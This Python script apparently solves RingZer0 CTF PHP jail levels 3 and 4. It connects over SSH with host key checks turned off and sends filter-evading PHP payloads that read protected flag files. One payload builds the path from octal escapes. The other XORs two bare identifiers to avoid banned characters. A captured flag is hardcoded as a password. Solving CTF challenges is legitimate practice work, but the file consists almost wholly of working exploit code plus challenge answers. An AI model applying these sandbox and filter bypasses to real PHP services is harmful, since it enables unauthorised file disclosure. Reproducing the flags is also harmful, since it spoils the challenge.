#!/usr/bin/env python3
import os
import re
import time

import pexpect

HOST = "challenges.ringzer0ctf.com"
LEVEL2_FLAG = "FLAG-YlxV8cCg84zvUtt595dla5un9EW57BCL"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9]+")


def octal_string_for_shell_to_php(s):
    return '"' + "".join(f"\\\\{ord(c):03o}" for c in s) + '"'


def run_payload(user, port, password, payload, timeout=12):
    child = pexpect.spawn(
        "ssh",
        [
            "-tt",
            "-o",
            "StrictHostKeyChecking=no",
            "-o",
            "UserKnownHostsFile=/dev/null",
            "-o",
            "PreferredAuthentications=password",
            "-o",
            "PubkeyAuthentication=no",
            "-p",
            str(port),
            f"{user}@{HOST}",
        ],
        encoding="utf-8",
        timeout=timeout,
    )
    transcript = ""
    child.expect(r"[Pp]assword:")
    transcript += child.before + child.after
    child.sendline(password)
    child.expect("Your input:", timeout=timeout)
    transcript += child.before + child.after
    child.sendline(payload)
    time.sleep(1.2)
    while True:
        try:
            chunk = child.read_nonblocking(size=4096, timeout=0.3)
            transcript += chunk
        except Exception:
            break
    child.close(force=True)
    return transcript


def main():
    nonce = os.environ.get("VERIFY_NONCE", f"VERIFY-phpjail4-{int(time.time())}")
    print(f"NONCE:{nonce}")

    level3_payload = "highlight_file(" + octal_string_for_shell_to_php("/home/level3/flag.txt") + ");"
    out3 = run_payload("level3", 10225, LEVEL2_FLAG, level3_payload)
    print("LEVEL3_TRANSCRIPT_BEGIN")
    print(out3)
    print("LEVEL3_TRANSCRIPT_END")
    flags3 = FLAG_RE.findall(out3)
    if not flags3:
        print("NO_LEVEL3_FLAG")
        return 2
    level3_flag = flags3[-1]
    print(f"LEVEL3_FLAG:{level3_flag}")

    # PHP 7 undefined bare identifiers become strings. These two filter-safe
    # identifiers XOR to "/home/level4/flag.txt", avoiding raw quotes, slash,
    # dot, dollar, and the banned letters a/c/s.
    level4_payload = "highlight_file(bPVTPbTPBPTbbPTPPbBHB^M8995M85458VM6817L606);"
    out4 = run_payload("level4", 10226, level3_flag, level4_payload)
    print("LEVEL4_TRANSCRIPT_BEGIN")
    print(out4)
    print("LEVEL4_TRANSCRIPT_END")
    flags4 = FLAG_RE.findall(out4)
    if not flags4:
        print("NO_LEVEL4_FLAG")
        return 3
    print(f"FLAG:{flags4[-1]}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
